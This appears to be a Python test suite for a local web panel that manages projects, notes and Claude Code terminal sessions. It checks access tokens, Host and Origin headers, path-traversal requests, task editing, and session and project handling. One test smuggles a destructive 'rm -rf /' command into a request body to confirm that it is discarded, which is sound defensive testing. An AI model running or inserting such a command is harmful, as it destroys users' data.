import base64
import http.client
import io
import json
import os
import queue
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

from managents import agentes, boveda, config, idioma, informe, puerta, reglas, servicios, servidor, sesiones, terminales, vivo
from tests.test_reglas import REGLA
from tests.test_servicios import Maquina, contenedor

TOKEN = "token-de-prueba"
PY = sys.executable
ID = "11111111-1111-4111-8111-111111111111"
OTRO_ID = "22222222-2222-4222-8222-222222222222"

FICHA = """---
proyecto: Demo
resumen: De qué va la demo
ruta: {ruta}
estado: activo
---

# Demo

Una cosa de prueba.
"""

TAREAS = """# Tareas — Demo

## Desarrollo

- [ ] Primera
- [x] Segunda, ya hecha
"""

BITACORA = """# Bitácora — Demo

## 2026-11-12 · Sesión de ayer

- Hecho: algo
- Seguir por: `fichero.py`
"""


class Espia(terminales.Terminales):
    """Terminales de verdad que apuntan lo que se les pide y ejecutan `cat` en su lugar."""

    def __init__(self):
        super().__init__()
        self.pedidas = []
        self.pausa = 0

    def abrir(self, proyecto, titulo, directorio, orden, sesion=None, **mas):
        self.pedidas.append(
            {
                "proyecto": proyecto,
                "titulo": titulo,
                "directorio": directorio,
                "orden": orden,
                "sesion": sesion,
                "entorno": mas.get("entorno"),
            }
        )
        time.sleep(self.pausa)
        return super().abrir(proyecto, titulo, directorio, ["cat"], sesion=sesion, **mas)


class ConServidor(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        raiz = Path(tmp.name)
        self.repo = raiz / "Projects" / "Demo"
        self.repo.mkdir(parents=True)
        (raiz / "Projects" / "SinFicha").mkdir()
        self.notas = raiz / "Boveda" / "Proyectos" / "Demo"
        self.notas.mkdir(parents=True)
        (raiz / "Boveda" / "Agente").mkdir()
        (raiz / "Boveda" / "Agente" / "Reglas.md").write_text("Busca primero en la bóveda.\n", encoding="utf-8")
        (self.notas / "Ficha.md").write_text(FICHA.format(ruta=self.repo), encoding="utf-8")
        (self.notas / "Tareas.md").write_text(TAREAS, encoding="utf-8")
        (self.notas / "Bitacora.md").write_text(BITACORA, encoding="utf-8")

        self.configuracion = config.Configuracion(
            boveda=raiz / "Boveda",
            proyectos=raiz / "Projects",
            sesiones=raiz / "sesiones",
            cache=raiz / "cache",
            datos=raiz / "datos",
            papelera=raiz / "papelera",
            codex=raiz / "codex",
            servicios=servicios.definir(
                {
                    "Demo": [
                        {"id": "infra", "tipo": "compose", "nombre": "Infraestructura"},
                        {"id": "api", "tipo": "proceso", "nombre": "API", "orden": ["npm", "start"], "puerto": 4200},
                    ]
                }
            ),
        )
        registros = sesiones.carpeta_de_sesiones(self.repo, self.configuracion.sesiones)
        registros.mkdir(parents=True)
        (registros / f"{ID}.jsonl").write_text(
            json.dumps({"type": "ai-title", "aiTitle": "Una sesión"})
            + "\n"
            + json.dumps(
                {
                    "type": "assistant",
                    "isSidechain": False,
                    "timestamp": "2026-11-10T10:00:00.000Z",
                    "gitBranch": "main",
                    "message": {"usage": {"input_tokens": 1000, "cache_read_input_tokens": 199000}},
                }
            )
            + "\n",
            encoding="utf-8",
        )

        self.lanzamientos = []
        self.maquina = Maquina()
        self.abiertas = Espia()
        self.addCleanup(self.abiertas.cerrar_todas)
        panel = servidor.Panel(
            self.configuracion,
            lanzar=lambda configuracion, directorio, orden: self.lanzamientos.append((directorio, orden)),
            hoy=lambda: "2026-11-12",
            operador=servicios.Operador(
                ejecutar=self.maquina.ejecutar, puerto_abierto=self.maquina.puerto_abierto, camino="/usr/bin"
            ),
            encargado=agentes.Agentes(ejecutar=self.maquina.ejecutar, claude="claude", camino="/usr/bin"),
            abiertas=self.abiertas,
        )
        self.panel = panel
        self.addCleanup(panel.vigia.parar)
        self.servidor = servidor.crear_servidor(panel, TOKEN)
        self.puerto = self.servidor.server_address[1]
        hilo = threading.Thread(target=lambda: self.servidor.serve_forever(poll_interval=0.01), daemon=True)
        hilo.start()
        self.addCleanup(self.servidor.server_close)
        self.addCleanup(self.servidor.shutdown)

    def pedir(self, metodo, ruta, cuerpo=None, token=TOKEN, host=None, origen=None, crudo=None, tamano=None):
        conexion = http.client.HTTPConnection("127.0.0.1", self.puerto, timeout=5)
        self.addCleanup(conexion.close)
        conexion.putrequest(metodo, ruta, skip_host=True)
        conexion.putheader("Host", host or f"127.0.0.1:{self.puerto}")
        if token is not None:
            conexion.putheader("X-ManAgents-Token", token)
        if origen is not None:
            conexion.putheader("Origin", origen)
        if tamano is not None:
            conexion.putheader("X-ManAgents-Tamano", tamano)
        datos = crudo if crudo is not None else (json.dumps(cuerpo).encode() if cuerpo is not None else None)
        if datos is not None:
            conexion.putheader("Content-Type", "application/json")
            conexion.putheader("Content-Length", str(len(datos)))
        conexion.endheaders(datos)
        respuesta = conexion.getresponse()
        contenido = respuesta.read()
        self.tipo = respuesta.getheader("Content-Type", "")
        self.politica = respuesta.getheader("Content-Security-Policy", "")
        if self.tipo.startswith("application/json"):
            return respuesta.status, json.loads(contenido)
        if self.tipo.startswith("font/"):
            return respuesta.status, contenido
        return respuesta.status, contenido.decode("utf-8")

    def flujo(self, token=TOKEN):
        """Abre el flujo de las terminales. La conexión vive hasta que se cierre la respuesta.

        (Como la respuesta no dice cuánto mide, `http.client` le cede la conexión: cerrar la
        `HTTPConnection` no cierra nada.)
        """
        conexion = http.client.HTTPConnection("127.0.0.1", self.puerto, timeout=5)
        conexion.putrequest("GET", "/api/terminales/flujo", skip_host=True)
        conexion.putheader("Host", f"127.0.0.1:{self.puerto}")
        if token is not None:
            conexion.putheader("X-ManAgents-Token", token)
        conexion.endheaders()
        respuesta = conexion.getresponse()
        self.addCleanup(respuesta.close)
        return respuesta

    def hasta(self, respuesta, condicion):
        """Líneas del flujo hasta la primera que cumpla la condición, incluida."""
        sucesos = []
        while True:
            linea = respuesta.readline()
            self.assertTrue(linea, f"El flujo se cerró antes de tiempo: {sucesos}")
            sucesos.append(json.loads(linea))
            if condicion(sucesos[-1]):
                return sucesos

    def espera(self, condicion, plazo=3):
        fin = time.monotonic() + plazo
        while time.monotonic() < fin:
            if condicion():
                return
            time.sleep(0.02)
        self.fail(f"No se cumplió en {plazo} s")


class Seguridad(ConServidor):
    def test_con_el_token_la_api_responde(self):
        estado, datos = self.pedir("GET", "/api/proyectos")
        self.assertEqual(estado, 200)
        self.assertEqual([p["nombre"] for p in datos["proyectos"]], ["Demo", "SinFicha"])

    def test_sin_token_la_api_responde_403(self):
        estado, _ = self.pedir("GET", "/api/proyectos", token=None)
        self.assertEqual(estado, 403)

    def test_con_un_token_equivocado_la_api_responde_403(self):
        estado, _ = self.pedir("GET", "/api/proyectos", token="otro")
        self.assertEqual(estado, 403)

    def test_con_otro_host_responde_403_aunque_el_token_sea_bueno(self):
        estado, _ = self.pedir("GET", "/api/proyectos", host=f"malo.example:{self.puerto}")
        self.assertEqual(estado, 403)

    def test_con_otro_host_tampoco_se_sirve_la_pagina(self):
        estado, _ = self.pedir("GET", "/", token=None, host=f"malo.example:{self.puerto}")
        self.assertEqual(estado, 403)

    def test_con_otro_origen_responde_403_aunque_el_token_sea_bueno(self):
        estado, _ = self.pedir(
            "POST", "/api/sesion", {"proyecto": "Demo"}, origen="http://malo.example"
        )
        self.assertEqual(estado, 403)
        self.assertEqual(self.lanzamientos, [])

    def test_el_origen_propio_se_acepta(self):
        estado, _ = self.pedir("GET", "/api/proyectos", origen=f"http://127.0.0.1:{self.puerto}")
        self.assertEqual(estado, 200)

    def test_la_pagina_se_sirve_sin_token_y_no_lo_contiene(self):
        estado, pagina = self.pedir("GET", "/", token=None)
        self.assertEqual(estado, 200)
        self.assertIn("<title>", pagina)
        self.assertNotIn(TOKEN, pagina)

    def test_la_biblioteca_3d_se_sirve_desde_el_propio_managents(self):
        for ruta in (
            "/vendor/three.module.js",
            "/vendor/three.core.js",
            "/vendor/addons/postprocessing/EffectComposer.js",
            "/escena.js",
            "/md.js",
        ):
            estado, contenido = self.pedir("GET", ruta, token=None)
            self.assertEqual(estado, 200, ruta)
            self.assertTrue(self.tipo.startswith("text/javascript"), ruta)
            self.assertTrue(contenido, ruta)

    def test_la_terminal_web_se_sirve_desde_el_propio_managents(self):
        for ruta, exporta in (
            ("/vendor/xterm/xterm.js", "Terminal"),
            ("/vendor/xterm/addon-fit.js", "FitAddon"),
            ("/vendor/xterm/addon-webgl.js", "WebglAddon"),
            ("/vendor/xterm/addon-unicode-graphemes.js", "UnicodeGraphemesAddon"),
            ("/terminal.js", "crearTerminal"),
        ):
            estado, contenido = self.pedir("GET", ruta, token=None)
            self.assertEqual(estado, 200, ruta)
            self.assertTrue(self.tipo.startswith("text/javascript"), ruta)
            self.assertRegex(contenido, r"export\s*(\{|function|const)", ruta)
            self.assertIn(exporta, contenido, ruta)
            self.assertNotIn("sourceMappingURL", contenido, ruta)
        estado, estilos = self.pedir("GET", "/vendor/xterm/xterm.css", token=None)
        self.assertEqual(estado, 200)
        self.assertTrue(self.tipo.startswith("text/css"))
        self.assertIn(".xterm", estilos)
        estado, _ = self.pedir("GET", "/vendor/xterm/LICENSE-xterm.txt", token=None)
        self.assertEqual(estado, 404)

    def test_la_pagina_carga_los_estilos_de_la_terminal_antes_que_los_suyos(self):
        _, pagina = self.pedir("GET", "/", token=None)
        self.assertIn('href="/vendor/xterm/xterm.css"', pagina)
        self.assertLess(pagina.index("/vendor/xterm/xterm.css"), pagina.index('href="/estilo.css"'))

    def test_la_terminal_web_no_carga_nada_de_fuera(self):
        importado = re.compile(r"""(?:from|import)\s*["']([^"']+)["']""")
        for ruta in ("/vendor/xterm/addon-fit.js", "/vendor/xterm/addon-webgl.js", "/terminal.js"):
            _, contenido = self.pedir("GET", ruta, token=None)
            for modulo in importado.findall(contenido):
                self.assertTrue(modulo.startswith(("/", "./")), f"{ruta} importa {modulo}")

    def test_la_hoja_de_estilos_compilada_se_sirve_como_css(self):
        estado, contenido = self.pedir("GET", "/estilo.css", token=None)
        self.assertEqual(estado, 200)
        self.assertTrue(self.tipo.startswith("text/css"))
        self.assertIn("--color-oro", contenido)

    def test_las_tipografias_se_sirven_desde_el_propio_managents(self):
        _, estilos = self.pedir("GET", "/estilo.css", token=None)
        rutas = sorted(set(re.findall(r"url\([\"']?([^)\"']+)", estilos)))
        self.assertTrue(rutas, "la hoja de estilos no declara ninguna tipografía")
        for ruta in rutas:
            self.assertTrue(ruta.startswith("/vendor/fuentes/"), ruta)
            estado, contenido = self.pedir("GET", ruta, token=None)
            self.assertEqual(estado, 200, ruta)
            self.assertEqual(self.tipo, "font/woff2", ruta)
            self.assertEqual(contenido[:4], b"wOF2", ruta)

    def test_la_politica_solo_deja_cargar_tipografias_del_propio_managents(self):
        self.pedir("GET", "/", token=None)
        self.assertIn("font-src 'self';", self.politica)

    def test_la_pagina_no_carga_nada_de_fuera(self):
        _, pagina = self.pedir("GET", "/", token=None)
        self.assertNotIn("http://", pagina)
        self.assertNotIn("https://", pagina)

    def test_solo_se_sirven_los_ficheros_de_la_web(self):
        for ruta in (
            "/../servidor.py",
            "/%2e%2e/servidor.py",
            "/servidor.py",
            "/web/../config.py",
            "/vendor/../../servidor.py",
            "/vendor/LICENSE-three.txt",
        ):
            estado, _ = self.pedir("GET", ruta, token=None)
            self.assertEqual(estado, 404, ruta)


class ElIdioma(ConServidor):
    def setUp(self):
        super().setUp()
        parche = mock.patch("managents.idioma._actual", "es")  # elegir uno lo cambia para todo el proceso
        parche.start()
        self.addCleanup(parche.stop)

    def textos(self):
        """Las constantes de `/textos.js`, que la página importa sin llave."""
        estado, modulo = self.pedir("GET", "/textos.js", token=None)
        self.assertEqual(estado, 200)
        self.assertTrue(self.tipo.startswith("text/javascript"), self.tipo)
        return {nombre: json.loads(valor) for nombre, valor in re.findall(r"^export const (\w+) = (.*);$", modulo, re.M)}

    def test_la_aplicacion_recibe_los_mismos_textos_que_la_pagina(self):
        estado, textos = self.pedir("GET", "/api/textos")
        self.assertEqual(estado, 200)
        self.assertEqual(textos, {nombre.lower(): valor for nombre, valor in self.textos().items()})
        self.assertEqual(self.pedir("GET", "/api/textos", token=None)[0], 403)

    def test_elegirlo_cambia_la_pagina_los_textos_y_los_errores_y_se_recuerda(self):
        self.assertIn('<html lang="es">', self.pedir("GET", "/", token=None)[1])
        self.assertEqual(self.pedir("POST", "/api/idioma", {"idioma": "en"}), (200, {"idioma": "en"}))
        pagina = self.pedir("GET", "/", token=None)[1]
        self.assertIn('<html lang="en">', pagina)
        self.assertIn('placeholder="Tasks and sessions"', pagina)
        textos = self.textos()
        self.assertEqual((textos["IDIOMA"], textos["REGION"], textos["TEXTOS"]["Nueva sesión"]), ("en", "en-GB", "New session"))
        self.assertEqual(self.pedir("GET", "/api/proyecto?nombre=Nada")[1]["error"], "There is no project called “Nada”.")
        self.assertEqual(idioma.recordado(self.configuracion.datos), "en")

    def test_la_pagina_no_deja_huecos_sin_rellenar(self):
        for codigo in idioma.IDIOMAS:
            with self.subTest(codigo), mock.patch("managents.idioma._actual", codigo):
                self.assertNotIn("{{", self.pedir("GET", "/", token=None)[1])

    def test_la_pagina_sabe_los_idiomas_que_hay_y_como_se_llama_cada_campo_de_la_bitacora(self):
        textos = self.textos()
        self.assertEqual(textos["IDIOMAS"], {"es": "Español", "en": "English"})
        self.assertEqual(textos["TEXTOS"], {})  # en español cada texto es el suyo
        self.assertEqual(textos["CAMPOS_DE_BITACORA"]["Seguir por"], ["Seguir por", "Next step"])

    def test_uno_que_no_esta_se_rechaza_y_no_cambia_nada(self):
        estado, datos = self.pedir("POST", "/api/idioma", {"idioma": "fr"})
        self.assertEqual((estado, datos["error"]), (400, "No hay textos en ese idioma."))
        self.assertEqual((idioma.actual(), idioma.recordado(self.configuracion.datos)), ("es", None))
        self.assertEqual(self.pedir("POST", "/api/idioma", {})[0], 400)

    def test_sin_llave_no_se_cambia(self):
        self.assertEqual(self.pedir("POST", "/api/idioma", {"idioma": "en"}, token=None)[0], 403)
        self.assertEqual(idioma.actual(), "es")


class Proyectos(ConServidor):
    def test_la_lista_resume_cada_proyecto(self):
        _, datos = self.pedir("GET", "/api/proyectos")
        demo, sin_ficha = datos["proyectos"]
        self.assertEqual(demo["resumen"], "De qué va la demo")
        self.assertEqual(demo["tareas_abiertas"], 1)
        self.assertEqual((demo["sesiones"], demo["planetas"]), (1, 1))
        self.assertEqual(demo["ultima_actividad"], "2026-11-10T10:00:00.000Z")
        self.assertTrue(demo["tiene_ficha"])
        self.assertFalse(sin_ficha["tiene_ficha"])

    def test_el_resumen_sale_en_el_idioma_elegido_si_la_ficha_lo_trae(self):
        ficha = self.notas / "Ficha.md"
        ficha.write_text(ficha.read_text().replace("\nruta:", "\nresumen_en: What the demo is about\nruta:", 1))

        def resumenes():
            return (self.pedir("GET", "/api/proyectos")[1]["proyectos"][0]["resumen"], self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["resumen"])

        self.assertEqual(resumenes(), ("De qué va la demo",) * 2)
        with mock.patch("managents.idioma._actual", "en"):
            self.assertEqual(resumenes(), ("What the demo is about",) * 2)
            ficha.write_text(ficha.read_text().replace("What the demo is about", ""))
            self.assertEqual(resumenes(), ("De qué va la demo",) * 2)  # vacío es como no tenerlo

    def test_el_detalle_trae_ficha_tareas_bitacora_y_sesiones(self):
        estado, datos = self.pedir("GET", "/api/proyecto?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertIn("Una cosa de prueba.", datos["ficha"])
        self.assertEqual(
            [(t["texto"], t["hecha"]) for t in datos["tareas"]],
            [("Primera", False), ("Segunda, ya hecha", True)],
        )
        self.assertEqual(datos["bitacora"][0]["titulo"], "2026-11-12 · Sesión de ayer")
        self.assertEqual(
            datos["seguir_por"], {"texto": "`fichero.py`", "entrada": "2026-11-12 · Sesión de ayer"}
        )
        self.assertEqual(
            [(s["id"], s["titulo"], s["contexto"]) for s in datos["sesiones"]],
            [(ID, "Una sesión", 200000)],
        )
        self.assertLessEqual(datos["arranque"]["caracteres"], 7000)

    def test_un_proyecto_sin_ficha_no_tiene_paso_siguiente(self):
        _, datos = self.pedir("GET", "/api/proyecto?nombre=SinFicha")
        self.assertIsNone(datos["seguir_por"])

    def test_un_proyecto_que_no_existe_da_404(self):
        estado, datos = self.pedir("GET", "/api/proyecto?nombre=Nada")
        self.assertEqual(estado, 404)
        self.assertIn("Nada", datos["error"])


class Tareas(ConServidor):
    def test_marcar_una_tarea_cambia_el_fichero_de_la_boveda(self):
        estado, datos = self.pedir(
            "POST", "/api/tarea", {"proyecto": "Demo", "linea": 4, "texto": "Primera", "hecha": True}
        )
        self.assertEqual(estado, 200)
        self.assertIn("- [x] Primera\n", (self.notas / "Tareas.md").read_text(encoding="utf-8"))
        self.assertEqual([t["hecha"] for t in datos["tareas"]], [True, True])

    def test_marcar_una_tarea_que_ya_no_esta_da_409_y_no_escribe(self):
        estado, _ = self.pedir(
            "POST", "/api/tarea", {"proyecto": "Demo", "linea": 4, "texto": "La borraron", "hecha": True}
        )
        self.assertEqual(estado, 409)
        self.assertEqual((self.notas / "Tareas.md").read_text(encoding="utf-8"), TAREAS)

    def test_archivar_pasa_las_hechas_a_tareas_hechas(self):
        estado, datos = self.pedir("POST", "/api/archivar", {"proyecto": "Demo"})
        self.assertEqual((estado, datos["movidas"]), (200, 1))
        self.assertEqual(
            (self.notas / "Tareas-hechas.md").read_text(encoding="utf-8").splitlines()[-1],
            "- 2026-11-12 · Segunda, ya hecha",
        )
        self.assertEqual([t["texto"] for t in datos["tareas"]], ["Primera"])

    def test_las_archivadas_se_cuentan_con_el_proyecto_y_se_leen_aparte(self):
        (self.notas / "Tareas-hechas.md").write_text("# Tareas hechas — Demo\n\n- 2026-11-01 · Una antigua\n", encoding="utf-8")
        self.assertEqual(self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["archivadas"], 1)
        self.assertEqual(self.pedir("POST", "/api/archivar", {"proyecto": "Demo"})[1]["archivadas"], 2)
        estado, datos = self.pedir("GET", "/api/archivadas?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertEqual(
            datos["archivadas"],
            [{"fecha": "2026-11-12", "texto": "Segunda, ya hecha"}, {"fecha": "2026-11-01", "texto": "Una antigua"}],
        )

    def test_sin_tareas_hechas_no_hay_archivadas(self):
        self.assertEqual(self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["archivadas"], 0)
        self.assertEqual(self.pedir("GET", "/api/archivadas?nombre=Demo"), (200, {"archivadas": []}))

    def test_un_cuerpo_que_no_es_json_da_400(self):
        estado, _ = self.pedir("POST", "/api/tarea", crudo=b"proyecto=Demo")
        self.assertEqual(estado, 400)

    def test_faltan_campos_da_400(self):
        estado, _ = self.pedir("POST", "/api/tarea", {"proyecto": "Demo", "linea": "4"})
        self.assertEqual(estado, 400)


class Sesiones(ConServidor):
    """Lo que se abre fuera del panel, en la terminal de la configuración (Konsole)."""

    def test_sesion_nueva_abre_claude_en_la_carpeta_del_proyecto_con_el_resumen(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "fuera": True})
        self.assertEqual(estado, 200)
        ((directorio, orden),) = self.lanzamientos
        self.assertEqual(directorio, self.repo)
        resumen = Path(orden[orden.index("--append-system-prompt-file") + 1])
        self.assertIn("Una cosa de prueba.", resumen.read_text(encoding="utf-8"))
        self.assertEqual(orden[-2:], ["-n", "Demo · 2026-11-12"])

    def test_reanudar_pasa_el_identificador_de_una_sesion_del_proyecto(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": ID, "fuera": True})
        self.assertEqual(estado, 200)
        self.assertEqual(self.lanzamientos[0][1][-2:], ["--resume", ID])

    def test_no_reanuda_una_sesion_que_no_es_del_proyecto(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": OTRO_ID, "fuera": True})
        self.assertEqual(estado, 404)
        self.assertEqual(self.lanzamientos, [])

    def test_lo_que_mande_el_navegador_de_mas_no_llega_a_la_orden(self):
        cuerpo = {"proyecto": "Demo", "fuera": True, "orden": ["rm", "-rf", "/"], "modelo": "--bare"}
        self.pedir("POST", "/api/sesion", cuerpo)
        orden = self.lanzamientos[0][1]
        self.assertNotIn("rm", orden)
        self.assertNotIn("--bare", orden)
        self.assertNotIn("--session-id", orden)

    def test_un_proyecto_sin_ficha_no_abre_sesion_con_resumen(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "SinFicha", "fuera": True})
        self.assertEqual(estado, 409)
        self.assertEqual(self.lanzamientos, [])

    def test_crear_ficha_abre_una_sesion_con_el_encargo(self):
        estado, _ = self.pedir("POST", "/api/ficha", {"proyecto": "SinFicha", "fuera": True})
        self.assertEqual(estado, 200)
        directorio, orden = self.lanzamientos[0]
        self.assertEqual(directorio.name, "SinFicha")
        self.assertIn("Ficha · SinFicha", orden)

    def test_no_se_crea_la_ficha_de_un_proyecto_que_ya_la_tiene(self):
        estado, _ = self.pedir("POST", "/api/ficha", {"proyecto": "Demo", "fuera": True})
        self.assertEqual(estado, 409)
        self.assertEqual(self.lanzamientos, [])

    def test_si_la_terminal_no_arranca_se_dice_por_que(self):
        def falla(configuracion, directorio, orden):
            raise FileNotFoundError("konsole")

        self.servidor.panel.lanzar = falla
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "fuera": True})
        self.assertEqual(estado, 500)
        self.assertIn("konsole", datos["error"])

    def test_fuera_solo_vale_si_es_verdadero(self):
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "fuera": "sí"})
        self.assertEqual(estado, 200)
        self.assertIn("terminal", datos)
        self.assertEqual(self.lanzamientos, [])


class CrearProyecto(ConServidor):
    NUEVO = {"proyecto": "Mareógrafo", "resumen": "Avisa de la marea", "tarea": "Leer la tabla"}

    def setUp(self):
        super().setUp()
        firma = {f"GIT_{quien}_{que}": "prueba@example.com" for quien in ("AUTHOR", "COMMITTER") for que in ("NAME", "EMAIL")}
        entorno = mock.patch.dict("os.environ", firma)
        entorno.start()
        self.addCleanup(entorno.stop)

    def test_se_crea_y_sale_en_el_panel_con_su_tarea(self):
        estado, datos = self.pedir("POST", "/api/proyecto", self.NUEVO)
        self.assertEqual((estado, datos), (200, {"proyecto": "Mareógrafo"}))
        _, lista = self.pedir("GET", "/api/proyectos")
        (suyo,) = [proyecto for proyecto in lista["proyectos"] if proyecto["nombre"] == "Mareógrafo"]
        self.assertTrue(suyo["tiene_ficha"])
        self.assertEqual(suyo["tareas_abiertas"], 1)
        self.assertEqual(suyo["ruta"], f"{lista['carpeta']}/Mareógrafo")
        self.assertEqual(self.abiertas.pedidas, [])

    def test_la_primera_tarea_puede_ir_vacia(self):
        estado, datos = self.pedir("POST", "/api/proyecto", {**self.NUEVO, "tarea": ""})
        self.assertEqual((estado, datos), (200, {"proyecto": "Mareógrafo"}))

    def test_repetido_o_con_mal_nombre_dice_por_que(self):
        estado, datos = self.pedir("POST", "/api/proyecto", {**self.NUEVO, "proyecto": "demo"})
        self.assertEqual(estado, 409)
        self.assertIn("Ya hay", datos["error"])
        estado, datos = self.pedir("POST", "/api/proyecto", {**self.NUEVO, "proyecto": "../fuera"})
        self.assertEqual(estado, 400)
        self.assertIn("nombre", datos["error"])

    def test_sin_la_llave_no_se_crea(self):
        estado, _ = self.pedir("POST", "/api/proyecto", self.NUEVO, token="otra")
        self.assertEqual(estado, 403)
        self.assertFalse((self.configuracion.proyectos / "Mareógrafo").exists())

    def test_definirlo_abre_dentro_una_sesion_con_el_encargo(self):
        self.pedir("POST", "/api/proyecto", self.NUEVO)
        estado, datos = self.pedir("POST", "/api/definir", {"proyecto": "Mareógrafo"})
        self.assertEqual(estado, 200)
        self.assertEqual(datos["terminal"]["titulo"], "Definir · Mareógrafo")
        (pedida,) = self.abiertas.pedidas
        self.assertEqual(pedida["directorio"], self.configuracion.proyectos / "Mareógrafo")
        self.assertIn("Acabo de crear este proyecto", pedida["orden"][-1])
        self.assertEqual(pedida["orden"][pedida["orden"].index("--session-id") + 1], pedida["sesion"])


class BorrarProyecto(ConServidor):
    def setUp(self):
        super().setUp()
        self.agentes_de_claude()
        self.maquina.responder(["systemctl", "--user", "is-active"], servicios.Resultado(3, "inactive\n", ""))

    def agentes_de_claude(self, *lista):
        self.maquina.responder(["claude", "agents"], servicios.Resultado(0, json.dumps(list(lista)), ""))

    def borrar(self, confirmacion="Demo", **mas):
        return self.pedir("POST", "/api/baja", {"proyecto": "Demo", "confirmacion": confirmacion}, **mas)

    def se_niega(self, motivo, codigo=409):
        """Lo dice antes, en la ventana, y también si se pide de todas formas."""
        _, revision = self.pedir("GET", "/api/baja?nombre=Demo")
        self.assertIn(motivo, " ".join(revision["impedimentos"]))
        estado, datos = self.borrar()
        self.assertEqual(estado, codigo)
        self.assertIn(motivo, datos["error"])
        self.assertTrue(self.repo.exists() and self.notas.exists())

    def test_revisar_dice_que_se_borra_y_no_toca_nada(self):
        estado, datos = self.pedir("GET", "/api/baja?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertEqual((datos["carpeta"], datos["notas"], datos["impedimentos"]), (str(self.repo), str(self.notas), []))
        self.assertIn("no tiene git", datos["avisos"][0])
        self.assertTrue(self.repo.exists() and self.notas.exists())
        self.assertFalse(self.configuracion.papelera.exists())

    def test_borrarlo_lo_quita_del_panel_y_su_coste_sigue_en_el_libro(self):
        registro = sesiones.carpeta_de_sesiones(self.repo, self.configuracion.sesiones) / f"{ID}.jsonl"
        with registro.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({"type": "cost-state", "totalCostUSD": 1.5}) + "\n")
        estado, datos = self.borrar()
        self.assertEqual((estado, datos["borrado"]), (200, "Demo"))
        self.assertEqual([Path(ruta).exists() for ruta in datos["papelera"]], [True, True])
        self.assertFalse(self.repo.exists() or self.notas.exists())
        self.assertTrue(registro.exists())
        self.assertEqual(self.panel.libro.totales()["Demo"]["coste"], 1.5)
        self.assertEqual([p["nombre"] for p in self.pedir("GET", "/api/proyectos")[1]["proyectos"]], ["SinFicha"])
        self.assertEqual(self.borrar()[0], 404)

    def test_sin_el_nombre_bien_escrito_no_se_borra(self):
        self.assertEqual(self.borrar("demo")[0], 400)
        self.assertEqual(self.pedir("POST", "/api/baja", {"proyecto": "Demo"})[0], 400)
        self.assertEqual(self.borrar(token="otra")[0], 403)
        self.assertTrue(self.repo.exists() and self.notas.exists())

    def test_con_una_sesion_abierta_no_se_borra_y_al_acabar_si(self):
        _, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.se_niega("Tiene una sesión abierta")
        self.pedir("POST", "/api/terminal", {"id": datos["terminal"]["id"], "accion": "cerrar"})
        self.assertEqual(self.borrar()[0], 200)

    def test_una_sesion_que_ya_acabo_no_impide_aunque_su_pestana_siga(self):
        _, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.pedir("POST", "/api/terminal", {"id": datos["terminal"]["id"], "accion": "teclas", "datos": "\x04"})
        limite = time.monotonic() + 5
        while self.abiertas.lista()[0]["viva"] and time.monotonic() < limite:
            time.sleep(0.01)
        self.assertEqual([terminal["viva"] for terminal in self.abiertas.lista()], [False])
        self.assertEqual(self.borrar()[0], 200)

    def test_con_un_agente_en_marcha_no_se_borra(self):
        self.agentes_de_claude({"id": "ab12cd34", "cwd": str(self.repo), "kind": "background", "name": "x", "state": "working", "pid": 7})
        self.se_niega("Tiene un agente en marcha")

    def test_si_no_se_sabe_si_hay_agentes_no_se_borra(self):
        self.maquina.responder(["claude", "agents"], FileNotFoundError(2, "No such file or directory", "claude"))
        self.se_niega("No se pudo preguntar por las sesiones en segundo plano")

    def test_con_un_servicio_en_marcha_no_se_borra(self):
        self.maquina.responder(["systemctl", "--user", "is-active"], servicios.Resultado(0, "active\n", ""))
        self.se_niega("El servicio «API» está en marcha")

    def test_si_no_se_sabe_de_un_servicio_avisa_y_deja_seguir(self):
        self.maquina.responder(["docker"], servicios.Resultado(1, "", "Cannot connect to the Docker daemon"))
        _, datos = self.pedir("GET", "/api/baja?nombre=Demo")
        self.assertEqual(datos["impedimentos"], [])
        self.assertIn("Servicio «Infraestructura»: Cannot connect", datos["avisos"][1])
        self.assertEqual(self.borrar()[0], 200)


class LasReglas(ConServidor):
    """Con git de verdad y un `claude` que solo dice su versión."""

    def setUp(self):
        super().setUp()
        raiz = self.repo.parents[1]
        limpio = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        entorno = mock.patch.dict(os.environ, {**limpio, "HOME": str(raiz), "GIT_CONFIG_NOSYSTEM": "1"}, clear=True)
        entorno.start()
        self.addCleanup(entorno.stop)
        subprocess.run(["git", "init", "-q", "-b", "main"], cwd=self.repo, check=True)
        skill = reglas.skills(self.configuracion) / "una"
        skill.mkdir(parents=True)
        (skill / "reglas.json").write_text(json.dumps({"lectura": ["*.sql"], "reglas": [REGLA]}))
        self.claude = raiz / "claude"
        self.version("2.1.357")
        self.panel.herramienta.claude = str(self.claude)
        self.ajustes = self.repo / ".claude" / "settings.local.json"

    def version(self, cual):
        self.claude.write_text(f"#!/bin/sh\necho '{cual} (Claude Code)'\n")
        self.claude.chmod(0o755)

    def mirar(self):
        estado, datos = self.pedir("GET", "/api/reglas?nombre=Demo")
        self.assertEqual(estado, 200, datos)
        return datos

    def activar(self, **mas):
        estado, datos = self.pedir("POST", "/api/reglas", {"proyecto": "Demo"}, **mas)
        if estado == 409 and "Este git no admite" in datos["error"]:
            self.skipTest("este git no admite ganchos en la configuración")
        return estado, datos

    def puestos(self, datos):
        return [control["puesto"] for control in datos["controles"]]

    def test_mirar_dice_que_falta_y_no_toca_nada(self):
        datos = self.mirar()
